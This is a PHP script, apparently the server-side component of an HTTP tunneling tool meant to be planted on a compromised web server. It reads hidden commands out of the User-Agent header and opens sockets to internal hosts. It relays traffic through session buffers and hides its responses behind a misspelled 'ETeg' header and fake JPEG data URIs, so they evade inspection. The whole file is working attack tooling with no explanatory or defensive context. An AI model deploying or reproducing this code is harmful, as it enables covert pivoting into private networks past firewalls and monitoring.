<?php
ini_set("allow_url_fopen", true);
ini_set("allow_url_include", true);
error_reporting(E_ERROR | E_PARSE);

if(version_compare(PHP_VERSION,'5.4.0','>=')) @http_response_code(HTTPCODE);

set_time_limit(0);
$headers = apache_request_headers();
$en = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
$de = "BASE64 CHARSLIST";
$UA = $_SERVER['HTTP_USER_AGENT'];
$cmd = substr($UA, strpos($UA,"KHTML,") + 6, strpos($UA,",like Gecko") - strpos($UA,"KHTML,") - 6);
$mark = substr($UA, strpos($UA,"7.3 ") + 4, strpos($UA," (KHTML,") - strpos($UA,"7.3 ") - 4);
$run = "run".$mark;
$writebuf = "writebuf".$mark;
$readbuf = "readbuf".$mark;

switch($cmd){
    case "CONNECT":
        {
            $ta = explode("/", substr($UA, strpos($UA,".6 ") + 3, strpos($UA," Safari") - strpos($UA,".6 ") - 3), 2);
            
            $target_ary = explode("|", base64_decode(strtr($ta[1], $de, $en)));
            $target = $target_ary[0];
            $port = (int)$target_ary[1];
            $res = fsockopen($target, $port, $errno, $errstr, 1);
            if ($res === false)
            {
                $hr = "{\"". "X-STATUS" ."\":\"". "FAIL" ."\",\"". "X-ERROR" ."\":\"". "Failed connecting to target" ."\"}";
                $hr = strtr(base64_encode($hr), $en, $de);
                header('ETeg: "'.$hr."\"");
                return;
            }

            stream_set_blocking($res, false);
            ignore_user_abort();

            @session_start();
            $_SESSION[$run] = true;
            $_SESSION[$writebuf] = "";
            $_SESSION[$readbuf] = "";
            session_write_close();

            while ($_SESSION[$run])
            {
                if (empty($_SESSION[$writebuf])) {
                    usleep(50000);
                }

                $readBuff = "";
                @session_start();
                $writeBuff = $_SESSION[$writebuf];
                $_SESSION[$writebuf] = "";
                session_write_close();
                if ($writeBuff != "")
                {
                    stream_set_blocking($res, false);
                    $i = fwrite($res, $writeBuff);
                    if($i === false)
                    {
                        @session_start();
                        $_SESSION[$run] = false;
                        session_write_close();
                        return;
                    }
                }
                stream_set_blocking($res, false);
                while ($o = fgets($res, 10)) {
                    if($o === false)
                    {
                        @session_start();
                        $_SESSION[$run] = false;
                        session_write_close();
                        return;
                    }
                    $readBuff .= $o;
                }
                if ($readBuff != ""){
                    @session_start();
                    $_SESSION[$readbuf] .= $readBuff;
                    session_write_close();
                }
            }
            fclose($res);
        }
        @header_remove('set-cookie');
        break;
    case "DISCONNECT":
        {
            @session_start();
            unset($_SESSION[$run]);
            unset($_SESSION[$readbuf]);
            unset($_SESSION[$writebuf]);
            session_write_close();
        }
        break;
    case "READ":
        {
            @session_start();
            $readBuffer = $_SESSION[$readbuf];
            $_SESSION[$readbuf] = "";
            $running = $_SESSION[$run];
            session_write_close();
            if ($running) {
                $hr = "{\"". "X-STATUS" ."\":\"". "OK" ."\"}";
                $hr = strtr(base64_encode($hr), $en, $de);
                header('ETeg: "'.$hr."\"");
                header("Connection: Keep-Alive");
                if($readBuffer)
                {
                    echo "data:image/jpg;base64," . strtr(base64_encode($readBuffer), $en, $de);
                }
            } else {
                $hr = "{\"". "X-STATUS" ."\":\"". "FAIL" ."\"}";
                $hr = strtr(base64_encode($hr), $en, $de);
                header('ETeg: "'.$hr."\"");
            }
        }
        break;
    case "FORWARD": 
        {
            @session_start();
            $running = $_SESSION[$run];
            session_write_close();
            if(!$running){
                $hr = "{\"". "X-STATUS" ."\":\"". "FAIL" ."\",\"". "X-ERROR" ."\":\"". "No more running, close now" ."\"}";
                $hr = strtr(base64_encode($hr), $en, $de);
                header('ETeg: "'.$hr."\"");
                return;
            }
            header('Content-Type: application/octet-stream');
            $rawPostData = '';
            $handle = fopen('php://input', 'r');
            if ($handle) {
                while (!feof($handle)) {
                    $rawPostData .= fread($handle, 8192);
                }
                fclose($handle);
            }
            if ($rawPostData) {
                @session_start();
                $_SESSION[$writebuf] .= base64_decode(strtr(str_replace("data:image/jpg;base64,","",$rawPostData), $de, $en));
                session_write_close();
            }
            $hr = "{\"". "X-STATUS" ."\":\"". "OK" ."\"}";
            $hr = strtr(base64_encode($hr), $en, $de);
            header('ETeg: "'.$hr."\"");
            header("Connection: Keep-Alive");
        }
        break;
    default: 
        {
            @session_start();
            session_write_close();
            exit("ok, 'this is done'");
        }
}
?>